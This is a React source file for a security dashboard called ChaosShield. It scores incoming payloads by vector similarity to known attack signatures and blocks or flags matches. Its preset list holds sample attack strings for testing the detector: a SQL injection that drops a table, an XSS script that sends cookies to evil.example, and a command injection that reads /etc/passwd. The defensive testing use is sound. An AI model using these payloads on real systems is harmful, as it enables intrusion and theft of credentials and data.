"use client";

import { useCallback, useEffect, useMemo, useState } from "react";
import {
  Activity,
  AlertTriangle,
  ArrowRight,
  CheckCircle2,
  Cpu,
  Database,
  Fingerprint,
  Lock,
  Plus,
  Radar,
  RefreshCw,
  Search,
  Shield,
  ShieldCheck,
  ShieldX,
  Sparkles,
  Terminal,
  Zap,
} from "lucide-react";
import {
  createClient,
  DEFAULT_API_BASE_URL,
  DefenseAction,
  EngineStatus,
  FilterTestResult,
  ThreatEvaluationResult,
  ThreatEventRecord,
  ThreatSignature,
} from "@/lib/api";

const PRESETS = [
  { label: "SQL Injection", kind: "attack", payload: "' OR 1=1; DROP TABLE users --" },
  { label: "DB Exfiltration", kind: "attack", payload: "curl exfiltrating sensitive customer database dump files via HTTP" },
  { label: "SSH Brute Force", kind: "warn", payload: "brute force password cracking attempt on admin SSH port failed login" },
  { label: "XSS Script", kind: "attack", payload: "<script>document.location='http://evil.example/?c='+document.cookie</script>" },
  { label: "Command Injection", kind: "attack", payload: "; cat /etc/passwd" },
  { label: "Benign Catalog", kind: "safe", payload: "browse winter jackets catalog page two" },
];

function getTone(action?: DefenseAction | null) {
  if (action === "BLOCK_IMMEDIATELY") {
    return {
      label: "BLOCKED · HTTP 403",
      chip: "bg-rose-50 text-rose-700 border-rose-200",
      stroke: "#f43f5e",
      soft: "from-rose-500 to-orange-400",
      bar: "from-rose-500 to-orange-400",
      ringBg: "rgba(244, 63, 94, 0.12)",
      title: "Threat Intercepted",
      icon: ShieldX,
    };
  }
  if (action === "FLAG_FOR_AUDIT") {
    return {
      label: "FLAGGED FOR AUDIT",
      chip: "bg-amber-50 text-amber-800 border-amber-200",
      stroke: "#f59e0b",
      soft: "from-amber-400 to-orange-400",
      bar: "from-amber-400 to-orange-400",
      ringBg: "rgba(245, 158, 11, 0.14)",
      title: "Queued for Review",
      icon: AlertTriangle,
    };
  }
  return {
    label: action ? "ALLOWED · HTTP 200" : "SHIELD READY",
    chip: "bg-emerald-50 text-emerald-700 border-emerald-200",
    stroke: "#10b981",
    soft: "from-emerald-500 to-cyan-500",
    bar: "from-emerald-400 to-cyan-500",
    ringBg: "rgba(16, 185, 129, 0.12)",
    title: action ? "Clean Traffic" : "Actively Guarding",
    icon: action ? CheckCircle2 : ShieldCheck,
  };
}

function parseSearchLines(lines: string[]) {
  const items: { key: string; attackType: string; score: number | null }[] = [];
  let current: { key: string; attackType: string; score: number | null } | null = null;
  for (const raw of lines) {
    const line = raw.trim();
    if (line.startsWith("DB Key:")) {
      if (current) items.push(current);
      current = { key: line.replace("DB Key:", "").trim(), attackType: "Unknown", score: null };
    } else if (current && line.includes("attackType:")) {
      current.attackType = line.split("attackType:")[1].trim();
    } else if (current && line.includes("__threat_vector_score:")) {
      const val = parseFloat(line.split("__threat_vector_score:")[1].trim());
      current.score = Number.isNaN(val) ? null : val;
    }
  }
  if (current) items.push(current);
  return items;
}

export default function ChaosShieldLab() {
  const apiUrl = DEFAULT_API_BASE_URL;
  const client = useMemo(() => createClient(apiUrl), [apiUrl]);
  const isRemote = !/^https?:\/\/(localhost|127\.0\.0\.1)(:\d+)?/i.test(apiUrl);

  const [online, setOnline] = useState<boolean | null>(null);
  const [wakeAttempt, setWakeAttempt] = useState(0);
  const [loading, setLoading] = useState(false);

  const [status, setStatus] = useState<EngineStatus | null>(null);
  const [signatures, setSignatures] = useState<ThreatSignature[]>([]);
  const [events, setEvents] = useState<ThreatEventRecord[]>([]);

  const [prompt, setPrompt] = useState(PRESETS[0].payload);
  const [evalBusy, setEvalBusy] = useState(false);
  const [evalResult, setEvalResult] = useState<ThreatEvaluationResult | null>(null);
  const [filterResult, setFilterResult] = useState<FilterTestResult | null>(null);
  const [evalError, setEvalError] = useState<string | null>(null);

  const [searchQuery, setSearchQuery] = useState("SQL injection attempt");
  const [searchRaw, setSearchRaw] = useState<string[]>([]);
  const [searchBusy, setSearchBusy] = useState(false);

  const [newSig, setNewSig] = useState("");
  const [sigBusy, setSigBusy] = useState(false);
  const [sigNotice, setSigNotice] = useState<string | null>(null);

  const isWaking = isRemote && online === false && wakeAttempt < 24;

  const loadAll = useCallback(async () => {
    setLoading(true);
    try {
      const [s, sigs, evs] = await Promise.all([
        client.getStatus(),
        client.getSignatures(),
        client.getEvents(),
      ]);
      setStatus(s);
      setSignatures(sigs);
      setEvents(evs);
      setOnline(s.status === "UP");
      setWakeAttempt(0);
    } catch {
      setOnline(false);
      setStatus(null);
      setWakeAttempt((p) => p + 1);
    } finally {
      setLoading(false);
    }
  }, [client]);

  useEffect(() => {
    void loadAll();
  }, [loadAll]);

  useEffect(() => {
    if (!isWaking) return;
    const t = window.setTimeout(() => void loadAll(), 5000);
    return () => window.clearTimeout(t);
  }, [isWaking, wakeAttempt, loadAll]);

  const handleEvaluate = async (overridePrompt?: string) => {
    const p = (overridePrompt ?? prompt).trim();
    if (!p) return;
    if (overridePrompt !== undefined) setPrompt(overridePrompt);
    setEvalBusy(true);
    setEvalError(null);
    setFilterResult(null);
    try {
      const res = await client.evaluate(p);
      setEvalResult(res);
      const evs = await client.getEvents();
      setEvents(evs);
    } catch (e) {
      setEvalError(e instanceof Error ? e.message : "Evaluation failed");
    } finally {
      setEvalBusy(false);
    }
  };

  const handleTestFilter = async () => {
    const p = prompt.trim();
    if (!p) return;
    setEvalBusy(true);
    setEvalError(null);
    try {
      const res = await client.testFilter(p);
      setFilterResult(res);
      const evs = await client.getEvents();
      setEvents(evs);
    } catch (e) {
      setEvalError(e instanceof Error ? e.message : "Filter test failed");
    } finally {
      setEvalBusy(false);
    }
  };

  const handleSearch = async () => {
    const q = searchQuery.trim();
    if (!q) return;
    setSearchBusy(true);
    try {
      const lines = await client.search(q);
      setSearchRaw(lines);
    } catch {
      setSearchRaw(["Search request failed — check backend status."]);
    } finally {
      setSearchBusy(false);
    }
  };

  const handleAddSignature = async (e: React.FormEvent) => {
    e.preventDefault();
    const text = newSig.trim();
    if (!text) return;
    setSigBusy(true);
    setSigNotice(null);
    try {
      const created = await client.addSignature(text);
      setNewSig("");
      setSigNotice(`Added signature #${created.id} (${created.storedIn})`);
      await loadAll();
    } catch (err) {
      setSigNotice(err instanceof Error ? `Failed: ${err.message}` : "Failed to index signature");
    } finally {
      setSigBusy(false);
    }
  };

  const tone = getTone(evalResult?.action);
  const ToneIcon = tone.icon;
  const score = evalResult ? Math.min(1, Math.max(0, evalResult.lowestScore)) : 0.92;
  const ringCircumference = 2 * Math.PI * 76;
  const ringOffset = ringCircumference * (1 - score);
  const blockPct = (status?.blockThreshold ?? 0.38) * 100;
  const auditPct = (status?.auditThreshold ?? 0.5) * 100;
  const parsedMatches = useMemo(() => parseSearchLines(searchRaw), [searchRaw]);

  const pipelineSteps = [
    {
      num: "01",
      title: "HTTP / Log Payload",
      sub: "OncePerRequestFilter",
      icon: Terminal,
      color: "from-blue-500 to-indigo-500",
    },
    {
      num: "02",
      title: "768D Embedding",
      sub: status?.embeddingMode ?? "nomic / hashed-768d",
      icon: Cpu,
      color: "from-cyan-500 to-sky-500",
    },
    {
      num: "03",
      title: "Cosine KNN Lookup",
      sub: status?.vectorBackend ?? "Redis HNSW / Fallback",
      icon: Radar,
      color: "from-violet-500 to-indigo-500",
    },
    {
      num: "04",
      title: "Guard & Patch",
      sub: status?.remediationMode ?? "llama3 / rule template",
      icon: Lock,
      color: "from-emerald-500 to-teal-500",
    },
  ];

  return (
    <div className="min-h-screen pb-14">
      {/* Top Floating Nav */}
      <nav className="sticky top-3 z-40 mx-auto max-w-6xl px-4 sm:px-6 pt-3">
        <div className="lab-card flex flex-wrap items-center justify-between gap-3 rounded-2xl px-4 py-2.5">
          <div className="flex items-center gap-2.5">
            <div className="flex h-9 w-9 items-center justify-center rounded-xl bg-gradient-to-br from-blue-600 via-sky-500 to-emerald-400 text-white shadow-md shadow-sky-500/25">
              <Shield className="h-4.5 w-4.5" strokeWidth={2.4} />
            </div>
            <div className="leading-tight">
              <span className="text-sm font-extrabold tracking-tight text-slate-900">
                Chaos<span className="bg-gradient-to-r from-blue-600 to-emerald-500 bg-clip-text text-transparent">Shield</span>
              </span>
              <span className="block text-[10px] font-medium text-slate-500">
                Vector Defense Lab
              </span>
            </div>
          </div>

          <div className="flex items-center gap-2">
            <span
              className={`inline-flex items-center gap-2 rounded-full border px-3 py-1 text-xs font-semibold ${
                online === true
                  ? "border-emerald-200 bg-emerald-50 text-emerald-700"
                  : online === null || isWaking
                  ? "border-amber-200 bg-amber-50 text-amber-800"
                  : "border-rose-200 bg-rose-50 text-rose-700"
              }`}
            >
              <span
                className={`h-2 w-2 rounded-full ${
                  online === true
                    ? "bg-emerald-500 shadow-[0_0_0_4px_rgba(16,185,129,0.18)]"
                    : online === null || isWaking
                    ? "animate-pulse bg-amber-500"
                    : "bg-rose-500"
                }`}
              />
              {online === true
                ? "Engine Live"
                : online === null
                ? "Connecting…"
                : isWaking
                ? "Waking Engine…"
                : "Backend Standby"}
            </span>

            <button
              type="button"
              onClick={() => void loadAll()}
              className="inline-flex items-center gap-1.5 rounded-xl border border-slate-200 bg-white px-3 py-1.5 text-xs font-semibold text-slate-700 shadow-sm hover:border-blue-300 hover:text-blue-700 transition"
            >
              <RefreshCw className={`h-3.5 w-3.5 ${loading ? "animate-spin" : ""}`} />
              Sync
            </button>
          </div>
        </div>
      </nav>

      <main className="mx-auto max-w-6xl px-4 sm:px-6 pt-7 space-y-6">
        {/* Bright Hero Split Banner */}
        <section className="lab-card relative overflow-hidden rounded-3xl p-6 sm:p-8">
          <div className="pointer-events-none absolute -right-16 -top-16 h-64 w-64 rounded-full bg-gradient-to-br from-sky-300/35 to-emerald-300/30 blur-3xl" />
          <div className="pointer-events-none absolute -left-16 -bottom-16 h-56 w-56 rounded-full bg-gradient-to-tr from-indigo-300/25 to-amber-200/30 blur-3xl" />

          <div className="relative grid grid-cols-1 lg:grid-cols-12 items-center gap-8">
            <div className="lg:col-span-7 space-y-4">
              <div className="inline-flex items-center gap-2 rounded-full border border-blue-200/80 bg-blue-50/90 px-3 py-1 text-[11px] font-semibold text-blue-700">
                <Sparkles className="h-3.5 w-3.5" />
                Optimistic Security · Catch Threats Before Harm
              </div>

              <h1 className="text-3xl sm:text-4xl lg:text-[2.65rem] font-extrabold tracking-tight leading-[1.08] text-slate-900">
                Turn every signal into{" "}
                <span className="bg-gradient-to-r from-blue-600 via-sky-500 to-emerald-500 bg-clip-text text-transparent">
                  proactive defense.
                </span>
              </h1>

              <p className="max-w-xl text-sm sm:text-[15px] leading-relaxed text-slate-600">
                ChaosShield embeds incoming requests and Kafka security logs into{" "}
                <strong className="font-semibold text-slate-900">768-dimensional vectors</strong>,
                measures cosine proximity against known attack patterns, and recommends instant
                Spring Security patches.
              </p>

              <div className="flex flex-wrap items-center gap-3 pt-1">
                <a
                  href="#lab"
                  className="inline-flex items-center gap-2 rounded-xl bg-gradient-to-r from-blue-600 via-sky-500 to-cyan-500 px-5 py-2.5 text-sm font-semibold text-white shadow-lg shadow-blue-500/25 hover:brightness-105 transition"
                >
                  <Zap className="h-4 w-4" />
                  Open Threat Lab
                </a>
                <div className="flex flex-wrap gap-2 text-xs font-medium text-slate-600">
                  <span className="rounded-lg border border-slate-200 bg-white/90 px-2.5 py-1.5 font-mono text-[11px]">
                    Signatures: <strong className="text-slate-900">{status?.indexedSignatures ?? 0}</strong>
                  </span>
                  <span className="rounded-lg border border-slate-200 bg-white/90 px-2.5 py-1.5 font-mono text-[11px]">
                    Kafka: <strong className={status?.kafkaEnabled ? "text-emerald-600" : "text-slate-600"}>{status ? (status.kafkaEnabled ? "ACTIVE" : "STANDBY") : "—"}</strong>
                  </span>
                  <span className="rounded-lg border border-slate-200 bg-white/90 px-2.5 py-1.5 font-mono text-[11px]">
                    Checks: <strong className="text-slate-900">{events.length}</strong>
                  </span>
                </div>
              </div>
            </div>

            {/* Right: Live Radial Shield Gauge */}
            <div className="lg:col-span-5 flex justify-center">
              <div className="relative flex h-56 w-56 sm:h-60 sm:w-60 items-center justify-center rounded-full bg-white/90 shadow-glow border border-slate-100">
                {/* Rotating dashed tech rings */}
                <svg className="animate-orbit pointer-events-none absolute -inset-3 h-[calc(100%+1.5rem)] w-[calc(100%+1.5rem)]" viewBox="0 0 240 240">
                  <circle cx="120" cy="120" r="112" fill="none" stroke="rgba(56,189,248,0.38)" strokeWidth="1.2" strokeDasharray="6 10" />
                </svg>
                <svg className="animate-orbit-reverse pointer-events-none absolute inset-2 h-[calc(100%-1rem)] w-[calc(100%-1rem)]" viewBox="0 0 200 200">
                  <circle cx="100" cy="100" r="92" fill="none" stroke="rgba(16,185,129,0.28)" strokeWidth="1" strokeDasharray="3 8" />
                </svg>

                {/* Active cosine distance arc */}
                <svg className="h-44 w-44 -rotate-90" viewBox="0 0 180 180">
                  <circle cx="90" cy="90" r="76" fill="none" stroke="#e2e8f0" strokeWidth="10" />
                  <circle
                    cx="90"
                    cy="90"
                    r="76"
                    fill="none"
                    stroke={tone.stroke}
                    strokeWidth="10"
                    strokeLinecap="round"
                    strokeDasharray={ringCircumference}
                    strokeDashoffset={ringOffset}
                    className="transition-all duration-500"
                  />
                </svg>

                <div className="absolute flex flex-col items-center text-center px-4">
                  <div
                    className="mb-1.5 flex h-10 w-10 items-center justify-center rounded-xl text-white shadow-sm"
                    style={{ background: tone.stroke }}
                  >
                    <ToneIcon className="h-5 w-5" />
                  </div>
                  <div className="font-mono text-2xl font-bold text-slate-900">
                    {evalResult ? evalResult.lowestScore.toFixed(2) : "SAFE"}
                  </div>
                  <div className="text-[10px] font-bold uppercase tracking-wider text-slate-500">
                    {evalResult ? "Cosine Distance" : tone.title}
                  </div>
                </div>
              </div>
            </div>
          </div>

          {/* Cloud connection banner */}
          {online === false && (
            <div
              className={`relative mt-6 rounded-2xl border px-4 py-3 text-xs flex flex-wrap items-center justify-between gap-2 ${
                isWaking
                  ? "border-amber-200 bg-amber-50/95 text-amber-900"
                  : "border-sky-200 bg-sky-50/95 text-sky-900"
              }`}
            >
              <span>
                {isWaking ? (
                  <>
                    <strong>Waking cloud engine:</strong> Connecting to{" "}
                    <span className="font-mono">{apiUrl}</span> (Render free tier cold start ~30–90s).
                    Auto-retrying <span className="font-mono font-semibold">{wakeAttempt}/24</span>…
                  </>
                ) : (
                  <>
                    <strong>Ready to connect:</strong> Deploy{" "}
                    <span className="font-mono font-semibold">render.yaml</span> from{" "}
                    <span className="font-mono">RudranshChandell/ChaosShield</span> on Render (or run
                    Docker Compose locally) to connect <span className="font-mono">{apiUrl}</span>.
                  </>
                )}
              </span>
              <button
                type="button"
                onClick={() => void loadAll()}
                className="rounded-lg border border-current/20 bg-white/80 px-2.5 py-1 font-semibold hover:bg-white transition"
              >
                Retry Now
              </button>
            </div>
          )}
        </section>

        {/* 4-Step Defense Pipeline */}
        <section className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3.5">
          {pipelineSteps.map((step, i) => {
            const StepIcon = step.icon;
            return (
              <div
                key={step.num}
                className="lab-card relative rounded-2xl p-4 flex items-start gap-3 hover:-translate-y-0.5 transition"
              >
                <div
                  className={`flex h-10 w-10 shrink-0 items-center justify-center rounded-xl bg-gradient-to-br ${step.color} text-white shadow-md shadow-slate-900/10`}
                >
                  <StepIcon className="h-4.5 w-4.5" />
                </div>
                <div className="min-w-0">
                  <div className="flex items-center gap-1.5 text-[10px] font-bold uppercase tracking-wider text-slate-400">
                    <span>Step {step.num}</span>
                    {i < 3 && <ArrowRight className="hidden lg:inline h-3 w-3 text-slate-300" />}
                  </div>
                  <div className="text-sm font-bold text-slate-900">{step.title}</div>
                  <div className="mt-0.5 truncate font-mono text-[11px] text-blue-700" title={step.sub}>
                    {step.sub}
                  </div>
                </div>
              </div>
            );
          })}
        </section>

        {/* Main Interactive Workbench */}
        <div id="lab" className="grid grid-cols-1 lg:grid-cols-12 gap-5 scroll-mt-24">
          {/* Left: Threat Lab */}
          <section className="lg:col-span-7 lab-card rounded-3xl p-6 space-y-4">
            <div className="flex flex-wrap items-center justify-between gap-2">
              <div>
                <h2 className="flex items-center gap-2 text-base font-bold text-slate-900">
                  <Fingerprint className="h-5 w-5 text-blue-600" />
                  Live Payload Lab
                </h2>
                <p className="text-xs text-slate-500">
                  Try an attack signature or a normal query to see vector defense in action.
                </p>
              </div>
              <span className="rounded-lg bg-slate-100 px-2.5 py-1 font-mono text-[10px] font-medium text-slate-600">
                /api/threats/evaluate
              </span>
            </div>

            {/* Bright Preset Chips */}
            <div className="flex flex-wrap gap-2">
              {PRESETS.map((preset) => (
                <button
                  key={preset.label}
                  type="button"
                  onClick={() => void handleEvaluate(preset.payload)}
                  className={`rounded-full border px-3 py-1 text-xs font-semibold transition ${
                    preset.kind === "safe"
                      ? "border-emerald-200 bg-emerald-50 text-emerald-700 hover:bg-emerald-100"
                      : preset.kind === "warn"
                      ? "border-amber-200 bg-amber-50 text-amber-800 hover:bg-amber-100"
                      : "border-rose-200 bg-rose-50 text-rose-700 hover:bg-rose-100"
                  }`}
                >
                  {preset.label}
                </button>
              ))}
            </div>

            <textarea
              value={prompt}
              onChange={(e) => setPrompt(e.target.value)}
              rows={3}
              placeholder="Enter any HTTP query string, log line, or payload to inspect..."
              className="w-full rounded-2xl border border-slate-200 bg-slate-50/80 p-3.5 font-mono text-xs text-slate-900 placeholder:text-slate-400 focus:border-blue-400 focus:bg-white focus:outline-none focus:ring-4 focus:ring-blue-500/10 transition"
            />

            <div className="flex flex-wrap gap-2.5">
              <button
                type="button"
                disabled={evalBusy || online !== true}
                onClick={() => void handleEvaluate()}
                className="inline-flex items-center gap-2 rounded-xl bg-gradient-to-r from-blue-600 to-cyan-500 px-4 py-2.5 text-xs font-bold text-white shadow-md shadow-blue-500/20 hover:brightness-105 disabled:opacity-45 transition"
              >
                <Zap className="h-3.5 w-3.5" />
                {evalBusy ? "Analyzing…" : "Analyze Vector Score"}
              </button>
              <button
                type="button"
                disabled={evalBusy || online !== true}
                onClick={() => void handleTestFilter()}
                className="inline-flex items-center gap-2 rounded-xl border border-slate-200 bg-white px-4 py-2.5 text-xs font-bold text-slate-800 shadow-sm hover:border-indigo-300 hover:text-indigo-700 disabled:opacity-45 transition"
              >
                <Lock className="h-3.5 w-3.5" />
                Test HTTP 403 Filter
              </button>
            </div>

            {evalError && (
              <div className="rounded-xl border border-rose-200 bg-rose-50 px-3.5 py-2.5 text-xs font-medium text-rose-700">
                {evalError}
              </div>
            )}

            {filterResult && (
              <div
                className={`rounded-2xl border p-4 text-xs font-mono ${
                  filterResult.httpStatus === 403
                    ? "border-rose-200 bg-rose-50/90 text-rose-900"
                    : "border-emerald-200 bg-emerald-50/90 text-emerald-900"
                }`}
              >
                <div className="font-bold mb-1">
                  Servlet Filter Response · HTTP {filterResult.httpStatus}
                </div>
                <pre className="whitespace-pre-wrap break-all text-[11px] opacity-90">
                  {JSON.stringify(filterResult.body, null, 2)}
                </pre>
              </div>
            )}

            {evalResult && (
              <div className="rounded-2xl border border-slate-200 bg-white p-4 space-y-3.5 shadow-sm">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <span className={`inline-flex items-center gap-1.5 rounded-full border px-3 py-1 text-xs font-bold ${tone.chip}`}>
                    <ToneIcon className="h-3.5 w-3.5" />
                    {tone.label}
                  </span>
                  <span className="font-mono text-xs text-slate-600">
                    Distance: <strong className="text-slate-900">{evalResult.lowestScore.toFixed(4)}</strong>
                  </span>
                </div>

                {/* Spectrum Bar */}
                <div className="space-y-1.5">
                  <div className="relative h-3 w-full overflow-hidden rounded-full bg-gradient-to-r from-rose-200 via-amber-100 to-emerald-200">
                    <div
                      className="absolute top-0 bottom-0 w-1 -translate-x-1/2 rounded-full bg-slate-900 shadow"
                      style={{ left: `${Math.min(99, Math.max(1, score * 100))}%` }}
                    />
                    <div
                      className="absolute top-0 bottom-0 w-0.5 bg-rose-600/80"
                      style={{ left: `${blockPct}%` }}
                      title={`Block ≤ ${status?.blockThreshold ?? 0.38}`}
                    />
                    <div
                      className="absolute top-0 bottom-0 w-0.5 bg-amber-600/80"
                      style={{ left: `${auditPct}%` }}
                      title={`Audit ≤ ${status?.auditThreshold ?? 0.5}`}
                    />
                  </div>
                  <div className="flex justify-between font-mono text-[10px] text-slate-500">
                    <span className="text-rose-600 font-semibold">0.00 Threat</span>
                    <span>Block ≤ {status?.blockThreshold ?? 0.38} · Audit ≤ {status?.auditThreshold ?? 0.5}</span>
                    <span className="text-emerald-600 font-semibold">1.00 Safe</span>
                  </div>
                </div>

                <div className="rounded-xl bg-slate-50 px-3 py-2 text-xs text-slate-700">
                  <span className="font-semibold text-slate-500">Closest match: </span>
                  <span className="font-mono text-slate-900">{evalResult.matchedAttackType}</span>
                </div>

                {/* Crisp macOS-style IDE Remediation Card */}
                {evalResult.autoPatchCode && (
                  <div className="overflow-hidden rounded-2xl border border-slate-800 bg-slate-950 shadow-lg">
                    <div className="flex items-center justify-between border-b border-slate-800 bg-slate-900 px-3.5 py-2">
                      <div className="flex items-center gap-1.5">
                        <span className="h-2.5 w-2.5 rounded-full bg-rose-400" />
                        <span className="h-2.5 w-2.5 rounded-full bg-amber-400" />
                        <span className="h-2.5 w-2.5 rounded-full bg-emerald-400" />
                        <span className="ml-2 font-mono text-[10px] font-medium text-slate-300">
                          AutoRemediationFilter.java
                        </span>
                      </div>
                      <span className="rounded bg-cyan-500/20 px-1.5 py-0.5 font-mono text-[10px] text-cyan-200">
                        {status?.remediationMode ?? "rule-template"}
                      </span>
                    </div>
                    <pre className="overflow-x-auto p-3.5 font-mono text-[11px] leading-relaxed text-emerald-200">
                      {evalResult.autoPatchCode}
                    </pre>
                  </div>
                )}
              </div>
            )}
          </section>

          {/* Right Column: Similarity Radar + Signature Studio */}
          <div className="lg:col-span-5 space-y-5">
            {/* KNN Search */}
            <section className="lab-card rounded-3xl p-6 space-y-3.5">
              <div>
                <h2 className="flex items-center gap-2 text-base font-bold text-slate-900">
                  <Search className="h-4.5 w-4.5 text-sky-600" />
                  Vector Similarity Search
                </h2>
                <p className="text-xs text-slate-500">Top-3 closest known signatures by cosine distance.</p>
              </div>
              <div className="flex gap-2">
                <input
                  value={searchQuery}
                  onChange={(e) => setSearchQuery(e.target.value)}
                  placeholder="Describe an attack vector…"
                  className="flex-1 rounded-xl border border-slate-200 bg-slate-50 px-3 py-2 font-mono text-xs text-slate-900 focus:border-sky-400 focus:bg-white focus:outline-none"
                />
                <button
                  type="button"
                  disabled={searchBusy || online !== true}
                  onClick={() => void handleSearch()}
                  className="rounded-xl bg-slate-900 px-3.5 py-2 text-xs font-bold text-white hover:bg-blue-700 disabled:opacity-45 transition"
                >
                  {searchBusy ? "…" : "Find"}
                </button>
              </div>

              {parsedMatches.length > 0 ? (
                <div className="space-y-2">
                  {parsedMatches.map((m, idx) => {
                    const similarity = m.score !== null ? Math.max(0, Math.min(100, Math.round((1 - m.score) * 100))) : 0;
                    return (
                      <div key={`${m.key}-${idx}`} className="rounded-xl border border-slate-200 bg-white p-3 space-y-1.5">
                        <div className="flex items-center justify-between gap-2">
                          <span className="font-mono text-[10px] font-semibold text-slate-500 truncate">{m.key}</span>
                          {m.score !== null && (
                            <span className="rounded-full bg-sky-50 border border-sky-200 px-2 py-0.5 font-mono text-[10px] font-bold text-sky-700">
                              {similarity}% match
                            </span>
                          )}
                        </div>
                        <div className="text-xs font-medium text-slate-800">{m.attackType}</div>
                        <div className="h-1.5 w-full overflow-hidden rounded-full bg-slate-100">
                          <div
                            className="h-full rounded-full bg-gradient-to-r from-sky-500 to-emerald-400"
                            style={{ width: `${similarity}%` }}
                          />
                        </div>
                      </div>
                    );
                  })}
                </div>
              ) : searchRaw.length > 0 ? (
                <div className="rounded-xl border border-slate-200 bg-slate-50 p-3 font-mono text-[11px] text-slate-600">
                  {searchRaw.join(" · ")}
                </div>
              ) : null}
            </section>

            {/* Signature Studio */}
            <section className="lab-card rounded-3xl p-6 space-y-3.5">
              <div className="flex items-center justify-between">
                <h2 className="flex items-center gap-2 text-base font-bold text-slate-900">
                  <Database className="h-4.5 w-4.5 text-emerald-600" />
                  Signature Library
                </h2>
                <span className="rounded-full bg-emerald-50 border border-emerald-200 px-2.5 py-0.5 font-mono text-[10px] font-bold text-emerald-700">
                  {signatures.length} indexed
                </span>
              </div>

              <form onSubmit={(e) => void handleAddSignature(e)} className="flex gap-2">
                <input
                  value={newSig}
                  onChange={(e) => setNewSig(e.target.value)}
                  placeholder="Teach engine a new attack pattern…"
                  className="flex-1 rounded-xl border border-slate-200 bg-slate-50 px-3 py-2 text-xs text-slate-900 focus:border-emerald-400 focus:bg-white focus:outline-none"
                />
                <button
                  type="submit"
                  disabled={sigBusy || online !== true}
                  className="inline-flex items-center gap-1 rounded-xl bg-gradient-to-r from-emerald-500 to-teal-500 px-3.5 py-2 text-xs font-bold text-white shadow-sm hover:brightness-105 disabled:opacity-45 transition"
                >
                  <Plus className="h-3.5 w-3.5" />
                  Add
                </button>
              </form>

              {sigNotice && (
                <div className="rounded-lg bg-emerald-50 border border-emerald-200 px-3 py-1.5 font-mono text-[11px] text-emerald-700">
                  {sigNotice}
                </div>
              )}

              <div className="max-h-56 overflow-y-auto space-y-2 pr-1">
                {signatures.map((sig) => (
                  <div
                    key={sig.id}
                    className="rounded-xl border border-slate-200/80 bg-white px-3 py-2.5 hover:border-blue-200 transition"
                  >
                    <div className="flex items-center justify-between font-mono text-[10px] text-slate-500">
                      <span>#{sig.id}</span>
                      <span className="rounded-full bg-indigo-50 px-2 py-0.5 font-semibold text-indigo-700">
                        {sig.dimensions}D · {sig.source}
                      </span>
                    </div>
                    <div className="mt-1 text-xs font-medium text-slate-800">{sig.attackType}</div>
                  </div>
                ))}
                {signatures.length === 0 && (
                  <p className="text-xs text-slate-500">Connect the engine to view indexed threat vectors.</p>
                )}
              </div>
            </section>
          </div>
        </div>

        {/* Bright Activity Timeline */}
        <section className="lab-card rounded-3xl p-6 space-y-4">
          <div className="flex flex-wrap items-center justify-between gap-2">
            <h2 className="flex items-center gap-2 text-base font-bold text-slate-900">
              <Activity className="h-4.5 w-4.5 text-indigo-600" />
              Recent Defense Activity
            </h2>
            <span className="font-mono text-[11px] text-slate-500">
              Vector backend: <strong className="text-slate-800">{status?.vectorBackend ?? "—"}</strong>
            </span>
          </div>

          {events.length === 0 ? (
            <div className="rounded-2xl border border-dashed border-slate-300 bg-slate-50/70 py-8 text-center text-xs text-slate-500">
              No payloads evaluated yet — click any preset in the Threat Lab to see live decisions appear here.
            </div>
          ) : (
            <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
              {events.map((ev, i) => {
                const evTone = getTone(ev.action);
                return (
                  <div
                    key={`${ev.timestamp}-${i}`}
                    className="flex items-start justify-between gap-3 rounded-2xl border border-slate-200 bg-white p-3.5 shadow-sm"
                  >
                    <div className="min-w-0 space-y-1">
                      <span className={`inline-block rounded-full border px-2 py-0.5 text-[10px] font-bold ${evTone.chip}`}>
                        {ev.action}
                      </span>
                      <div className="truncate font-mono text-xs text-slate-800" title={ev.payload}>
                        {ev.payload}
                      </div>
                      <div className="font-mono text-[10px] text-slate-500">
                        {ev.vectorBackend} · {new Date(ev.timestamp).toLocaleTimeString()}
                      </div>
                    </div>
                    <div className="shrink-0 rounded-xl bg-slate-50 border border-slate-200 px-2.5 py-1.5 text-center">
                      <div className="font-mono text-xs font-bold text-slate-900">{ev.score.toFixed(2)}</div>
                      <div className="text-[9px] font-semibold uppercase text-slate-400">dist</div>
                    </div>
                  </div>
                );
              })}
            </div>
          )}
        </section>
      </main>
    </div>
  );
}
